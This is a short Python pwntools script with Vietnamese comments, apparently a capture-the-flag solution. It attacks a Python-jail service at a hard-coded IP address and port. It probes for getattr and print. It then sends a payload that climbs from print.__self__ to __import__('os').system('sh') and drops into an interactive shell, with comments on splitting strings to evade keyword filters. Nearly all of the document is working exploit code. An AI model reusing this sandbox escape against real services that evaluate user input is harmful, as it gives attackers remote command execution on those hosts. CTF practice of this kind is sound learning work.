from pwn import *
import time

HOST = '66.228.49.41'
PORT = 41567

def check_existence():
    """Kiểm tra xem getattr và print có tồn tại không"""
    print("[*] Kiểm tra sự tồn tại của getattr và print...")
    try:
        p = remote(HOST, PORT, level='error')
        p.recvuntil(b'> ')
        
        # Test getattr
        p.sendline(b"getattr()")
        resp1 = p.recvline(timeout=2).decode().strip()
        print(f"    getattr() -> {resp1}")
        
        # Test print
        p.sendline(b"print()")
        resp2 = p.recvline(timeout=2).decode().strip()
        print(f"    print()   -> {resp2}")
        
        p.close()
        
        # Nếu trả về 'error' (TypeError) -> Tồn tại
        # Nếu trả về '... doesn't exist' (NameError) -> Không tồn tại
        if "doesn't exist" not in resp1:
            return True
    except:
        pass
    return False

def exploit():
    # 1. Kiểm tra điều kiện tiên quyết
    if not check_existence():
        print("[-] getattr không tồn tại hoặc bị chặn tên. Cần tìm hàm khác.")
        return

    print("\n[*] Tấn công bằng chuỗi getattr (dựa trên Write-up)...")
    
    # Payload Logic:
    # 1. Lấy module builtins từ hàm print: getattr(print, "__self__")
    # 2. Lấy hàm __import__ từ builtins:   getattr(..., "__import__")
    # 3. Import module os:                 ...("os")
    # 4. Lấy hàm system từ os:             getattr(..., "system")
    # 5. Gọi shell:                        ...("sh")
    
    # Để bypass filter từ khóa (nếu có), ta cắt nhỏ chuỗi:
    # "__self__" -> "_"+"_self_"+...
    # Tuy nhiên, nếu server chặn phép cộng (+) ở top-level, ta cứ thử payload nguyên bản trước.
    # Vì "Direct function call" thường chỉ check node ngoài cùng.
    
    final_payload = "getattr(getattr(getattr(print, '__self__'), '__import__')('os'), 'system')('sh')"
    
    print(f"[*] Sending Payload: {final_payload}")
    
    p = remote(HOST, PORT)
    p.recvuntil(b'> ')
    p.sendline(final_payload.encode())
    
    # Nếu thành công, ta sẽ không nhận được 'error' mà sẽ mất prompt
    # Chuyển sang interactive để gõ lệnh
    print("[+] Payload sent! Switching to interactive mode...")
    print("[!] Hãy thử gõ: ls, cat flag.txt, id ...")
    
    p.interactive()

if __name__ == "__main__":
    exploit()